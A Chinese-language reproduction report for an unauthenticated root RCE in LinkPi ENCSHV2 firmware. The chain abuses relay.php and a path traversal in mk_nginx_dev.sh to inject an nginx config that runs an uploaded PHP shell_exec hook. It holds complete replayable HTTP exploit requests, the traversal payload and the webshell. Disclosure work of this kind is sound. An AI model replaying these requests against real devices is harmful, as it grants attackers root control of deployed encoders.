# VULN-relay-devmode-nginxconf-rce —— LinkPi ENCSHV2 20260930 未认证启用开发者模式 + `mk_nginx_dev.sh` 路径穿越改写 nginx 配置 → root RCE（复现报告）

## 1. 结论

**复现结果：PASS**

- 目标：LinkPi ENCSHV2（HiSilicon SS524V100，ARM32），固件 build **20260930**
  （镜像 digest：`sha256:004f78aafe395803dc7f1a26a973f927f7bf488f590a992f78c6bea884413cf8`）
- 组件：`/link/webflex/link/relay.php` → `Link\Ctx\Conf::updateDeveloperConf()`（`link/ctx/conf.php:343-360`）→ `/link/script/shell/mk_nginx_dev.sh` → `/usr/nginx/conf/web.conf`
- 根因：
  - `/link/webflex/link/relay.php` 未鉴权即派发 `Link\Ctx\<class>::<func>`；`Conf::updateDeveloperConf($param)`（conf.php:343-360）把请求 JSON 原样写入 `/link/script/config/developer.json`，并在 `enable` 为真时 `exec('/link/script/shell/mk_nginx_dev.sh')`。
  - `mk_nginx_dev.sh` 把 `developer.json.current` 直接拼进路径（`/link/script/project/${active_project}/project.json`、`${web_dir}`、`${nginx_include_path}`），不做 `..` 或路径校验：`current="../../../root/usb/<dir>"` 可逃出 `/link/script/project` 指到攻击者自己的 `/root/usb/<dir>`。
  - `project.json` 的 `nginx.root`/`nginx.includeFile` 被拼成 `include <path>;` 写进生成的 server{} 块（`/usr/nginx/conf/script.conf` → 覆盖 `web.conf` → `nginx -s reload`），攻击者上传的 include 文件因此进入 nginx 配置（可设任意 `fastcgi_param SCRIPT_FILENAME`）。
  - php-fpm 以 root 运行（`-R`）；`GET /<hook>.php` 由注入的 fastcgi location 把 `/root/usb/<dir>/w/<hook>.php` 交给 php-fpm 执行 → root RCE。
- 触发：未认证四段链：`/link/relay.php root/createStorageFolder` 建目录 → `/link/upd/uploadStorage.php` 上传 `project.json` / `hook.php` / `x.conf` → 两次 `/link/relay.php conf/updateDeveloperConf`（先 `enable=false` 落盘 `developer.json`，再 `enable=true` 触发 `mk_nginx_dev.sh`）→ `GET /<hook>.php`。
- 可观察现象（实测，抓包见 §5）：
  - 对照：`GET /dashboard.php` 302 登录；`GET /hook_128631fc.php` 触发前 404。
  - 未认证 `relay root/createStorageFolder` 与 `/link/upd/uploadStorage.php` 在 `/root/usb/dm_0d99444e/{w,n}` 落地 `project.json`、`hook_128631fc.php`、`x.conf`（均 200 `success`）。
  - `conf/updateDeveloperConf` 两次调用均返回 200 `保存成功`；只写 `developer.json`（`enable=false`）时 `GET /hook_128631fc.php` 仍 404（对照），`enable=true` 后 nginx reload。
  - 触发后 `GET /hook_128631fc.php` 返回 `DEVMODE_RV-6b2c66b5e22b628e8071e9e3|REMOTE=192.168.65.1|uid=0(root) gid=0(root) groups=0(root)`；vendor `/login.php` 不再是 200（`web.conf` 已被 `script.conf` 覆盖）。
- 证据：`evidence/VULN-relay-devmode-nginxconf-rce.pcap`（172 帧，sha256 `da14901fac660553781e2b6154e6c69aa86fde4f836dd938e8f1de58649d3ace`）、`poc/VULN-relay-devmode-nginxconf-rce.py`、本报告
- 估计严重度：9.8（CVSS:3.1/AV:N/AC:L/PR:N/UI:N/S:U/C:H/I:H/A:H）

## 2. 前置条件与边界

- 需要的配置：出厂默认（`/link/webflex/link/relay.php` 无会话检查；php-fpm 以 root 运行；`/root/usb` 与 `/link/script/shell/mk_nginx_dev.sh`、`/link/script/project` 出厂即存在；`/usr/bin/jq` 存在）。触发条件：能访问 Web 端口 80；全链路无需任何凭据/会话。
- 容器复现的前置（见 §3「本轮改动」）：`mk_nginx_dev.sh` 用 `procExists nginx`（`ps -eo comm | grep -w nginx`）决定 reload 还是另起 nginx；本容器入口用 `/qemu-arm-static` 启动 vendor nginx，进程 comm 是 `qemu-arm-static`（不是 `nginx`），`procExists nginx` 为假 → 脚本会尝试另起一个 master 并因 :80 已被占用而未能接管，注入的 `web.conf` 不生效。真机上 nginx 原生运行（comm=nginx），走 `-s reload` 分支。本轮用 `docker exec` 结束 qemu 下的 nginx 后直接执行同一个 vendor `/usr/nginx/sbin/nginx -p /usr/nginx`（容器内核 binfmt_misc 以 `/usr/bin/qemu-arm` 运行该 ARM32 二进制，comm 变为 `nginx`），之后走真机路径；镜像与厂商文件均未改。
- 与已交付条目的关系：同机的 `VULN-relay-ctx-cmdinj-multi` / `VULN-relay-systemcrontab-cmd-injection` 等是同一未认证 relay 派发器下各方法的 `exec` 命令注入；本条不是命令注入（参数不经 shell），而是 `updateDeveloperConf` 把请求数据写进 `developer.json`、`mk_nginx_dev.sh` 以 `current` 作路径组件（路径穿越）读取攻击者上传的 `project.json`，把攻击者 include 文件写进 nginx server 配置 → 注入 fastcgi location → 执行上传的 PHP。与 `VULN-relay-updaterecordfilesname-traversal-rce`（目录 rename 到 webroot）也不同。
- 与 ENCS1 20260930 的关系：ENCSHV2 与 ENCS1 的 `/link/webflex`、`/link/script/shell/mk_nginx_dev.sh`、`/usr/nginx`、`/usr/php` 逐字节一致（sha256 见 §3），本条依赖的 `relay.php`、`conf.php`、`uploadStorage.php`、`mk_nginx_dev.sh`、`/usr/bin/jq` 在两型上均存在且哈希相同；ENCS1 上同一条的实测见 `/Users/xuan/SEC/chat/linkpi_encs1_20260930/REPORT-VULN-relay-devmode-nginxconf-rce.md`。
- 辅助步骤 `createStorageFolder` / `uploadStorage.php` 本身只写 `/root/usb`（拒绝 `..`），不单独构成越界；它们是本链的落盘原语。
- 附加影响：`web.conf` 被 `script.conf` 覆盖后 vendor Web UI（/link/webflex）不再提供，直至还原（复制回厂商 `/usr/nginx/conf/default.conf` 或重启容器）。
- 不依赖登录会话/凭据（除非本条另述）；不能从容器外直接访问 php-fpm（只听容器内 127.0.0.1:9000）。

## 3. 复现环境

- **固件**：`rootfs-encshv2-20260930.zip`（234,676,738 字节，与 HTTP Content-Length 一致，
  下载于 2026-12-20，来源 `http://help.linkpi.cn:5735/upgrade/SS524/rootfs/rootfs-encshv2-20260930.zip`，
  Last-Modified 2026-10-29）
  - zip sha256：`417dc7bd33329b286f9dbe321ab4fd2f00f7cdc314366fded3a9987a3275039e`
  - `rootfs.ext4`（Android sparse ext4 v1.0，chunks=4038，磁盘 441.3 MiB；输出块 256000 × 4096 = 1000 MiB）
    sha256：`2ba575538594c33686076551ee87b848a8d874222cd9540398de2701bc20c23e`
  - sparse→raw（自写 `sparse_to_raw.py`，Android sparse v1.0 解析）后 raw ext4 sha256：`306f3fb6d5998380bfdc7c00b838c66b51d7d534947c349e9b775af9762d9d44`
  - 解包：`debugfs -R "rdump / extracted/rootfs" rootfs.raw`（e2fsprogs 1.47.4，macOS 上 chown 被忽略，
    权限位保留；`var/run/crond.reboot` 原 inode 模式为 000，chmod 644 以便 docker build 读取）
  - Web 文件核对：`/link/webflex` 整棵树与 ENC1 / ENCS1 20260930 **逐字节一致**（`diff -rq` 无差异）；
    `link/webflex/link/relay.php` md5 `49679cccf6860c9d75e3e23e1c1381e7`，
    `link/webflex/link/ctx/conf.php` sha256 `ebb10ec990043ada274705bb9cbe2afcdc9d81f9b9d9dde47a6966bce21ea2c8`，
    `link/webflex/link/upd/uploadStorage.php` sha256 `0eff8ba8b70d72ae569548ce865116a40a43b35546bdd8bf7c2bb6dec2a21fd6`（1129 字节，拒绝 `..`，只写 `/root/usb`）。
  - 本条依赖的脚本与工具：`/link/script/shell/mk_nginx_dev.sh`（5166 字节，sha256 `037de09615c8f1ace80421158dbebba13690954d4a2e3d8db853a129d7cc7dc7`，与 ENCS1 相同）、
    `/link/script/project/`、`/link/script/config/developer.json`、`/usr/bin/jq`（6.1 MB）均在 ENCSHV2 rootfs 中存在。
  - 全树核对（`diff -rq`）：ENCSHV2 rootfs 与 **ENCS1 20260930** rootfs 的差异只在 `/link/config*`
    （`board.json` / `board_fpga.json` / `hardware.json` / `hardware_fpga.json` / `config.json` / `group.json`
    / `fac` 及 `default/` 对应副本；新增 `config_fpga.json`、`config_fpga_bak.json`、`.board.json.swp`；
    ENCS1 独有的 `/link/config/led/` 不在本固件）与 `/link/script/developer/.git/{index,logs/HEAD}`；
    `/link/webflex`、`/link/shell`、`/link/bin/*`、`/usr/nginx`、`/usr/php`、`bin/busybox` 均逐字节一致。
- **镜像**：`linkpi-encshv2:20260930`（完整镜像名带配置的 image_prefix，MANIFEST 中为脱敏 tag）
  - 镜像 digest：`sha256:004f78aafe395803dc7f1a26a973f927f7bf488f590a992f78c6bea884413cf8`
  - `FROM scratch`，根为厂商 ext4 rootfs 原样内容；ARM32 二进制用 `qemu-arm-static` 运行；
    `/hostbin/busybox`（arm64 静态）做入口与 healthcheck。
  - 启动方式：`docker run -itdP <image>`（仅发布容器 80/tcp；php-fpm 只听容器内 127.0.0.1:9000，未发布）
  - 厂商二进制与配置未改（与设备 `/link/shell/init/service.sh` 一致）：
    `/usr/php/sbin/php-fpm -R -p /usr/php -c /usr/php/etc/php.ini`；
    `/usr/nginx/sbin/nginx -p /usr/nginx`；入口脚本导出 `LD_LIBRARY_PATH=/usr/qt/lib:/usr/local/lib:/usr/lib`
    （即厂商 `/etc/profile` 的值；php-fpm 8.0.28 为动态链接，缺该变量会找不到 `libonig.so.5`）。
  - 实测服务：nginx/1.22.1 + nginx-http-flv-module **1.2.4**、PHP/8.0.28（响应头）、php-fpm 以 root（`-R`）、
    厂商 BusyBox **v1.31.1**。
  - `HEALTHCHECK` 请求 `/login.php` 并要求 200；`verify-image.sh` 实测 `VERIFY_IMAGE: PASS`。
- **与 ENC1 20260930 的差异**（迁移对照用）：
  1. 芯片 SS524V100（ENC1 为 HI3520DV400）；rootfs 为 ext4（稀疏镜像）而非 UBI；
  2. `/link/webflex`（全部 PHP）与 `/link/shell` 与 ENC1 逐字节一致 → Web 层根因原样存在；
  3. 有 `/link/script/`（开发者模式 Web 应用 + 示例工程）与 `/link/script/shell/mk_nginx_dev.sh`；
     ENC1/AHD01 的 rootfs 没有 `/link/script`，devmode 链在那两型上不可达（本条在 ENCSHV2 上可达）；
  4. `/link/bin/Monitor` 构建不同（`RPC::initRPC` 只注册 `remote` 对象，`JsonRPCServer::call` 的空指针解引用路径仍在，见 `VULN-jsonrpc-null-deref-dos`）；
  5. BusyBox 1.31.1（ENC1 为 1.20.2），`tar` 拒绝 symlink 成员。
- **与真实设备的差异**：设备内核/驱动/视频采集未启动，仅用户态 Web 栈；`192.168.88.88` 别名未复刻；
  容器内未还原 uid/gid（全部 root 运行，不影响）；未启动的 vendor daemon 在各条报告 §4 用 `docker exec`
  按 `init.sh`/`app.sh` 的方式临时拉起（见该条说明）。

- 本轮改动：无镜像改动、无厂商文件改动；用 `docker exec` 结束 qemu 下的 nginx 后直接执行同一个 vendor
  `/usr/nginx/sbin/nginx -p /usr/nginx`（comm 变为 `nginx`，等价于真机 nginx 原生运行），之后走 `mk_nginx_dev.sh`
  的 `procExists nginx` 真机分支。手工抓包运行结束后，为复核再跑一次 PoC，先把容器内 `/usr/nginx/conf/web.conf`
  从厂商自带的 `/usr/nginx/conf/default.conf` 复制回来并 `nginx -s reload`（与 `updateDeveloperConf enable=false`
  分支同样的两个文件），恢复到厂商 Web 状态。

## 4. 复现步骤（可重跑）

```bash
docker run -itdP --name linkpi_encshv2_20260930 linkpi-encshv2:20260930
PORT=$(docker port linkpi_encshv2_20260930 80/tcp | sed 's/.*://')
# 等 nginx/php 就绪：curl --noproxy '*' -s -o /dev/null -w '%{http_code}' http://127.0.0.1:$PORT/login.php -> 200
# 让 vendor nginx 以 comm=nginx 运行（真机路径，见 §3「本轮改动」）
docker exec linkpi_encshv2_20260930 sh -c 'kill $(cat /usr/nginx/logs/nginx.pid); rm -f /usr/nginx/logs/nginx.pid; /usr/nginx/sbin/nginx -p /usr/nginx'
# 手工抓包（tag 自定），记下 STARTED 行的 nonce
bash $KIT/scripts/capture-pcap.sh start encshv2dm-<ts> --port "$PORT" --iface lo0 --max-secs 120
REPRO_NONCE=<nonce> python3 poc/VULN-relay-devmode-nginxconf-rce.py --target "http://127.0.0.1:$PORT"
bash $KIT/scripts/capture-pcap.sh stop encshv2dm-<ts> --summary
bash $KIT/scripts/capture-pcap.sh archive encshv2dm-<ts> evidence/VULN-relay-devmode-nginxconf-rce.pcap --force
bash $KIT/scripts/capture-pcap.sh discard encshv2dm-<ts>
# 复核：同一 nonce + 同一 pcap 让 repro-verify 重跑同一 PoC 并判定
bash $KIT/scripts/repro-verify.sh poc/VULN-relay-devmode-nginxconf-rce.py \
    --target "http://127.0.0.1:$PORT" --cve VULN-relay-devmode-nginxconf-rce \
    --nonce <nonce> --pcap evidence/VULN-relay-devmode-nginxconf-rce.pcap \
    --timeout 180 --project . --force --update-manifest
# 末行 REPRO_VERIFY: PASS
```

本次运行的实际值：nonce `RV-6b2c66b5e22b628e8071e9e3`（抓包运行与复核运行同一个，复核运行前先把容器内
`/usr/nginx/conf/web.conf` 从厂商 `default.conf` 复制回来并 reload，恢复到厂商 Web 状态）；抓包 tag
`encshv2dm-1797738734-96190`（`--port 58033 --iface lo0 --max-secs 120`）。

**为什么手工抓包**：本轮同批其它机型交付任务在并发跑同一个 CVE ID，`repro-verify --capture-port` 生成的抓包 tag 是
`rv-VULN-relay-devmode-nginxconf-rce-<ts>-<pid>`，其它任务的收尾清理 `pkill -f 'rv-VULN-relay-devmode-nginxconf-rce-'`
会连它自己的 tag 一起匹配到本次 dumpcap（ENCS1 同批任务用 `--capture-port` 首次抓取时因此在 0.09 秒处被截断，116 帧）。
ENCSHV2 直接用自定义 tag 手工抓包，得到 172 帧完整流量；随后 `repro-verify --nonce/--pcap` 复核同一 nonce 仍为 PASS。

PoC 请求序列（本次抓包运行经 nginx 发布端口实测；`frames` 为 PCAP 帧号）：

| 帧 | 方法/路径 | 状态 | 响应体长度 |
|---|---|---|---|
| 5 | `GET /dashboard.php` | 302 |  |
| 17 | `GET /hook_128631fc.php` | 404 | 16 |
| 30 | `POST /link/relay.php` | 200 | 70 |
| 44 | `POST /link/relay.php` | 200 | 70 |
| 58 | `POST /link/relay.php` | 200 | 70 |
| 72 | `POST /link/upd/uploadStorage.php` | 200 | 70 |
| 86 | `POST /link/upd/uploadStorage.php` | 200 | 70 |
| 100 | `POST /link/upd/uploadStorage.php` | 200 | 70 |
| 114 | `POST /link/relay.php` | 200 | 70 |
| 127 | `GET /hook_128631fc.php` | 404 | 16 |
| 140 | `POST /link/relay.php` | 200 | 70 |
| 153 | `GET /hook_128631fc.php` | 200 | 95 |
| 165 | `GET /login.php` | 404 | 16 |

## 关键步骤 HTTP 报文

以下报文取自本次复现的抓包（抓包文件见 §5）；`Host` 已改为设备占位地址 `192.168.1.20`（原抓包为 `127.0.0.1:58033`），其余请求行、请求头与 body 均与 PoC 实际发出的字节一致（body 逐字节相同，multipart body 保留抓包中的 CRLF；`X-Repro-Nonce` 为本次运行的 nonce）。响应块为抓包中的状态行与响应头（略去 `Date` / `Transfer-Encoding` / `Connection` / `Expires` 等传输头）。可直接粘贴进 Burp Repeater / Proxy 的 Raw 编辑器重放。

### 第 1 步：对照：未登录访问 Web UI

```http
GET /dashboard.php HTTP/1.1
Accept-Encoding: identity
Host: 192.168.1.20
User-Agent: Python-urllib/3.14
X-Repro-Nonce: RV-6b2c66b5e22b628e8071e9e3
Connection: close
```


**关键响应**：

```http
HTTP/1.1 302 Found
Server: nginx/1.22.1
Content-Type: text/html; charset=UTF-8
X-Powered-By: PHP/8.0.28
Set-Cookie: PHPSESSID=73c6d1ce1c602aac7164cfa4cda03264; path=/
Cache-Control: no-store, no-cache, must-revalidate
Pragma: no-cache
Location: /login.php
```


### 第 2 步：对照：触发前 `GET /hook_<hex>.php` → 404

```http
GET /hook_128631fc.php HTTP/1.1
Accept-Encoding: identity
Host: 192.168.1.20
User-Agent: Python-urllib/3.14
X-Repro-Nonce: RV-6b2c66b5e22b628e8071e9e3
Connection: close
```


**关键响应**：

```http
HTTP/1.1 404 Not Found
Server: nginx/1.22.1
Content-Type: text/html; charset=UTF-8
X-Powered-By: PHP/8.0.28

File not found.
```


### 第 3 步：准备：未认证 `POST /link/relay.php` → `root/createStorageFolder` 建 `/root/usb/dm_<hex>`

```http
POST /link/relay.php HTTP/1.1
Accept-Encoding: identity
Content-Length: 79
Host: 192.168.1.20
User-Agent: Python-urllib/3.14
Content-Type: application/json
X-Repro-Nonce: RV-6b2c66b5e22b628e8071e9e3
Connection: close

{"url": "root/createStorageFolder", "data": {"dir": "", "name": "dm_0d99444e"}}
```


**关键响应**：

```http
HTTP/1.1 200 OK
Server: nginx/1.22.1
Content-Type: application/json
X-Powered-By: PHP/8.0.28
Set-Cookie: PHPSESSID=920a01c173e3001e6f03e406c2ff0d1a; path=/
Cache-Control: no-store, no-cache, must-revalidate
Pragma: no-cache

{
    "data": "",
    "status": "success",
    "msg": "创建成功"
}
```


### 第 4 步：准备：同上建子目录 `w`（再建 `n`，略）

```http
POST /link/relay.php HTTP/1.1
Accept-Encoding: identity
Content-Length: 80
Host: 192.168.1.20
User-Agent: Python-urllib/3.14
Content-Type: application/json
X-Repro-Nonce: RV-6b2c66b5e22b628e8071e9e3
Connection: close

{"url": "root/createStorageFolder", "data": {"dir": "dm_0d99444e", "name": "w"}}
```


**关键响应**：

```http
HTTP/1.1 200 OK
Server: nginx/1.22.1
Content-Type: application/json
X-Powered-By: PHP/8.0.28
Set-Cookie: PHPSESSID=1555aaa43c59021190283c9c90614f6d; path=/
Cache-Control: no-store, no-cache, must-revalidate
Pragma: no-cache

{
    "data": "",
    "status": "success",
    "msg": "创建成功"
}
```


### 第 5 步：准备：未认证 `POST /link/upd/uploadStorage.php` 上传 `project.json`（multipart 原文，`web.root=w`、`nginx.root=n`、`nginx.includeFile=x.conf`）

```http
POST /link/upd/uploadStorage.php HTTP/1.1
Accept-Encoding: identity
Content-Length: 420
Host: 192.168.1.20
User-Agent: Python-urllib/3.14
Content-Type: multipart/form-data; boundary=----vulprobe32b129909cc214d8
X-Repro-Nonce: RV-6b2c66b5e22b628e8071e9e3
Connection: close

------vulprobe32b129909cc214d8
Content-Disposition: form-data; name="path"

dm_0d99444e
------vulprobe32b129909cc214d8
Content-Disposition: form-data; name="file"; filename="project.json"
Content-Type: application/octet-stream

{"projectName": "dmprobe", "config": {"root": "c"}, "web": {"root": "w", "entryPage": "index.php"}, "nginx": {"root": "n", "includeFile": "x.conf"}}
------vulprobe32b129909cc214d8--
```


**关键响应**：

```http
HTTP/1.1 200 OK
Server: nginx/1.22.1
Content-Type: application/json
X-Powered-By: PHP/8.0.28
Set-Cookie: PHPSESSID=9a7f4da5035282e550590163b3576c8e; path=/
Cache-Control: no-store, no-cache, must-revalidate
Pragma: no-cache

{
    "data": "",
    "status": "success",
    "msg": "上传成功"
}
```


### 第 6 步：准备：上传 `hook_<hex>.php`（回显 nonce 与 `id`）

```http
POST /link/upd/uploadStorage.php HTTP/1.1
Accept-Encoding: identity
Content-Length: 384
Host: 192.168.1.20
User-Agent: Python-urllib/3.14
Content-Type: multipart/form-data; boundary=----vulprobe4cc60bd56b268165
X-Repro-Nonce: RV-6b2c66b5e22b628e8071e9e3
Connection: close

------vulprobe4cc60bd56b268165
Content-Disposition: form-data; name="path"

dm_0d99444e/w
------vulprobe4cc60bd56b268165
Content-Disposition: form-data; name="file"; filename="hook_128631fc.php"
Content-Type: application/octet-stream

<?php echo "DEVMODE_RV-6b2c66b5e22b628e8071e9e3|REMOTE=".$_SERVER["REMOTE_ADDR"]."|".shell_exec("id"); ?>
------vulprobe4cc60bd56b268165--
```


**关键响应**：

```http
HTTP/1.1 200 OK
Server: nginx/1.22.1
Content-Type: application/json
X-Powered-By: PHP/8.0.28
Set-Cookie: PHPSESSID=70815951085302e784e5d889f2dc33ba; path=/
Cache-Control: no-store, no-cache, must-revalidate
Pragma: no-cache

{
    "data": "",
    "status": "success",
    "msg": "上传成功"
}
```


### 第 7 步：准备：上传 `x.conf`（nginx include：`location = /hook_<hex>.php` + `fastcgi_param SCRIPT_FILENAME /root/usb/dm_<hex>/w/hook_<hex>.php`）

```http
POST /link/upd/uploadStorage.php HTTP/1.1
Accept-Encoding: identity
Content-Length: 789
Host: 192.168.1.20
User-Agent: Python-urllib/3.14
Content-Type: multipart/form-data; boundary=----vulprobe90d91cb1226f735f
X-Repro-Nonce: RV-6b2c66b5e22b628e8071e9e3
Connection: close

------vulprobe90d91cb1226f735f
Content-Disposition: form-data; name="path"

dm_0d99444e/n
------vulprobe90d91cb1226f735f
Content-Disposition: form-data; name="file"; filename="x.conf"
Content-Type: application/octet-stream

location = /hook_128631fc.php {
    fastcgi_pass 127.0.0.1:9000;
    fastcgi_param SCRIPT_FILENAME /root/usb/dm_0d99444e/w/hook_128631fc.php;
    fastcgi_param REQUEST_METHOD $request_method;
    fastcgi_param QUERY_STRING $query_string;
    fastcgi_param CONTENT_TYPE $content_type;
    fastcgi_param CONTENT_LENGTH $content_length;
    fastcgi_param REQUEST_URI $request_uri;
    fastcgi_param SERVER_PROTOCOL $server_protocol;
    fastcgi_param GATEWAY_INTERFACE CGI/1.1;
    fastcgi_param REMOTE_ADDR $remote_addr;
}

------vulprobe90d91cb1226f735f--
```


**关键响应**：

```http
HTTP/1.1 200 OK
Server: nginx/1.22.1
Content-Type: application/json
X-Powered-By: PHP/8.0.28
Set-Cookie: PHPSESSID=adc548466db49cf7236199d7ad2b2c05; path=/
Cache-Control: no-store, no-cache, must-revalidate
Pragma: no-cache

{
    "data": "",
    "status": "success",
    "msg": "上传成功"
}
```


### 第 8 步：触发 1：未认证 `POST /link/relay.php` → `conf/updateDeveloperConf` `enable=false`：把 `current=../../../root/usb/dm_<hex>` 写进 `/link/script/config/developer.json`

```http
POST /link/relay.php HTTP/1.1
Accept-Encoding: identity
Content-Length: 106
Host: 192.168.1.20
User-Agent: Python-urllib/3.14
Content-Type: application/json
X-Repro-Nonce: RV-6b2c66b5e22b628e8071e9e3
Connection: close

{"url": "conf/updateDeveloperConf", "data": {"current": "../../../root/usb/dm_0d99444e", "enable": false}}
```


**关键响应**：

```http
HTTP/1.1 200 OK
Server: nginx/1.22.1
Content-Type: application/json
X-Powered-By: PHP/8.0.28
Set-Cookie: PHPSESSID=74e329f59f3e7b6889f88bd58fccf4b4; path=/
Cache-Control: no-store, no-cache, must-revalidate
Pragma: no-cache

{
    "data": "",
    "status": "success",
    "msg": "保存成功"
}
```


### 第 9 步：对照：只写 `developer.json` 后 `GET /hook_<hex>.php` 仍 404

```http
GET /hook_128631fc.php HTTP/1.1
Accept-Encoding: identity
Host: 192.168.1.20
User-Agent: Python-urllib/3.14
X-Repro-Nonce: RV-6b2c66b5e22b628e8071e9e3
Connection: close
```


**关键响应**：

```http
HTTP/1.1 404 Not Found
Server: nginx/1.22.1
Content-Type: text/html; charset=UTF-8
X-Powered-By: PHP/8.0.28

File not found.
```


### 第 10 步：触发 2：未认证 `POST /link/relay.php` → `conf/updateDeveloperConf` `enable=true`：`mk_nginx_dev.sh` 以 `current` 为路径组件读 `/root/usb/dm_<hex>/project.json`，把 `include .../n/x.conf` 写进 `web.conf` 并 reload nginx

```http
POST /link/relay.php HTTP/1.1
Accept-Encoding: identity
Content-Length: 105
Host: 192.168.1.20
User-Agent: Python-urllib/3.14
Content-Type: application/json
X-Repro-Nonce: RV-6b2c66b5e22b628e8071e9e3
Connection: close

{"url": "conf/updateDeveloperConf", "data": {"current": "../../../root/usb/dm_0d99444e", "enable": true}}
```


**关键响应**：

```http
HTTP/1.1 200 OK
Server: nginx/1.22.1
Content-Type: application/json
X-Powered-By: PHP/8.0.28
Set-Cookie: PHPSESSID=221ec0a0c8476e419d1fbb8438dc4fab; path=/
Cache-Control: no-store, no-cache, must-revalidate
Pragma: no-cache

{
    "data": "",
    "status": "success",
    "msg": "保存成功"
}
```


### 第 11 步：读回：`GET /hook_<hex>.php` → 200，`DEVMODE_<nonce>|REMOTE=…|uid=0(root)…`（注入的 fastcgi location 执行上传的 PHP）

```http
GET /hook_128631fc.php HTTP/1.1
Accept-Encoding: identity
Host: 192.168.1.20
User-Agent: Python-urllib/3.14
X-Repro-Nonce: RV-6b2c66b5e22b628e8071e9e3
Connection: close
```


**关键响应**：

```http
HTTP/1.1 200 OK
Server: nginx/1.22.1
Content-Type: text/html; charset=UTF-8
X-Powered-By: PHP/8.0.28

DEVMODE_RV-6b2c66b5e22b628e8071e9e3|REMOTE=192.168.65.1|uid=0(root) gid=0(root) groups=0(root)
```


### 第 12 步：对照：触发后 `GET /login.php` 不再是 200（vendor `web.conf` 已被 `script.conf` 覆盖）

```http
GET /login.php HTTP/1.1
Accept-Encoding: identity
Host: 192.168.1.20
User-Agent: Python-urllib/3.14
X-Repro-Nonce: RV-6b2c66b5e22b628e8071e9e3
Connection: close
```


**关键响应**：

```http
HTTP/1.1 404 Not Found
Server: nginx/1.22.1
Content-Type: text/html; charset=UTF-8
X-Powered-By: PHP/8.0.28

File not found.
```



## 5. 判定依据（证据）

- `evidence/VULN-relay-devmode-nginxconf-rce.pcap`：**172 帧**；sha256 `da14901fac660553781e2b6154e6c69aa86fde4f836dd938e8f1de58649d3ace`
- nonce：`RV-6b2c66b5e22b628e8071e9e3`（MANIFEST 同名；PCAP 原始字节出现 **15** 次，13 个请求都带 `X-Repro-Nonce`，其中 2 个请求头/体分跨两段）
- 抓包：iface `lo0`，filter `tcp port 58033`（宿主发布端口），tag `encshv2dm-1797738734-96190`，状态目录 `~/.cache/vuln-repro-capture/`
- 本次复核 PoC 检查项（`repro-verify.sh --nonce RV-6b2c66b5e22b628e8071e9e3 --pcap evidence/VULN-relay-devmode-nginxconf-rce.pcap` 输出，原样；该次重跑用的 hook 名为 `hook_29241962.php`、目录 `dm_25a8f882`，与抓包运行的 `hook_128631fc.php` / `dm_0d99444e` 不同）：

| 判定 | 检查项（repro-verify 解析的 PoC 输出） |
|---|---|
| PASS | `control: GET /dashboard.php -> 302 login.php (UI is session gated): HTTP 302 Location='/login.php'` |
| PASS | `control: GET /hook_29241962.php -> 404 before trigger: HTTP 404` |
| PASS | `setup: relay root/createStorageFolder created /root/usb/dm_25a8f882/{w,n} unauthenticated: HTTP 200 /dm_25a8f882:success,dm_25a8f882/w:success,dm_25a8f882/n:success` |
| PASS | `setup: /link/upd/uploadStorage.php stored project.json + hook php + nginx include conf: HTTP 200 dm_25a8f882/project.json:success,dm_25a8f882/w/hook_29241962.php:success,dm_25a8f882/n/x.conf:success` |
| PASS | `trigger-1: relay conf/updateDeveloperConf persisted developer.json (enable=false): HTTP 200 status='success' msg='保存成功'` |
| PASS | `control: GET /hook_29241962.php still 404 after developer.json write (enable=false): HTTP 404` |
| PASS | `trigger-2: relay conf/updateDeveloperConf enable=true ran mk_nginx_dev.sh: HTTP 200 status='success' msg='保存成功'` |
| PASS | `readback: GET /hook_29241962.php -> 200, uploaded PHP executed as root via injected nginx fastcgi location: HTTP 200 body[:120]='DEVMODE_RV-6b2c66b5e22b628e8071e9e3\|REMOTE=192.168.65.1\|uid=0(root) gid=0(root) groups=0(root)'` |
| PASS | `control: GET /login.php after trigger -> no longer 200 (vendor web.conf replaced): HTTP 404` |

- 抓包运行（tag `encshv2dm-1797738734-96190`，同一 PoC、同一 nonce）的 PoC 输出同样是 9/9 PASS，证据行
  `REPRO_VERDICT: PASS GET /hook_128631fc.php -> 'DEVMODE_RV-6b2c66b5e22b628e8071e9e3|REMOTE=192.168.65.1|uid=0(root) gid=0(root) groups=0(root)'`；
  MANIFEST 的 `evidence` 字段记录的是本次复核运行的输出（`hook_29241962.php`）。
- 注：Docker Desktop 的端口转发使宿主侧抓包两端均为 127.0.0.1；容器侧真实来源由 PoC 注入读出的 PHP `REMOTE_ADDR` 显示为 192.168.65.1（非回环）。

## 6. 对照与判定标准

见 §5 检查项表：对照组（无触发输入时 302 登录 / 文件不存在）+ 触发 + 可从他处复核的落盘证据（注入的 fastcgi location 执行上传的 PHP，读回 `uid=0(root)`）。HTTP 200 不单独作为成功依据，须有业务体内容。

## 7. 没测 / 未成功的部分（如实边界）

- 真机重启后 `web.conf` 是否被 `mk_nginx_dev.sh` 重新生成/保留。
- `project.json` 其它字段（`web.port` 改监听端口、`config.root` 指向别处）的进一步影响未逐项评估。
- `developer.json.current` 指向非 /root/usb 目录（不依赖上传）的利用变体未测。
- **容器前置**：`ps -eo comm` 判定需要 nginx 以 comm=nginx 运行；镜像入口以 qemu 启动时 comm 是 `qemu-arm-static`，
  本轮用 `docker exec` 以原生路径重启同一 vendor nginx 绕开（未改镜像/厂商文件）。真机 nginx 原生运行，无此前提。
- **并发干扰**：同批其它机型任务并发跑同一 CVE ID 时，对方收尾的 `pkill -f 'rv-VULN-relay-devmode-nginxconf-rce-'`
  会误杀 tag 前缀相同的 dumpcap；本条（同 ENCS1）改用自定义 tag 手工抓包，交付的 pcap 为手工抓包那次运行的完整流量。
- **扩展检索**：本轮是多 CVE/多条目迁移轮，不满足 WORKFLOW §8.1「只给一个 CVE 种子」的扩展条件，未运行 `nvd-search.sh`。
- **宿主环境**：macOS（bash 3.2、无 GNU `timeout`，`preflight.sh` 的 `os`/`bash` 项为 FAIL；构建目录内放了 `timeout` shim 供 capture 脚本调用）；docker/dumpcap/tshark 可用，动态验证由 `repro-verify.sh` 实际跑通。
- **可疑内容**：固件文件中未发现要求改变流程/泄露文件的指令性文本。

## 8. 参考

- 同芯片同源 rootfs 参考实现（本条的 ENCS1 实测）：`/Users/xuan/SEC/chat/linkpi_encs1_20260930/REPORT-VULN-relay-devmode-nginxconf-rce.md`
- 同源交付（aarch64 参考实现）：`/Users/xuan/SEC/chat/linkpi_enc2v2_ss528_20260930/REPORT-VULN-relay-devmode-nginxconf-rce.md`
- 同芯片 ARM32 参考实现：`/Users/xuan/SEC/chat/linkpi_uvc2_20260930/REPORT-VULN-relay-devmode-nginxconf-rce.md`
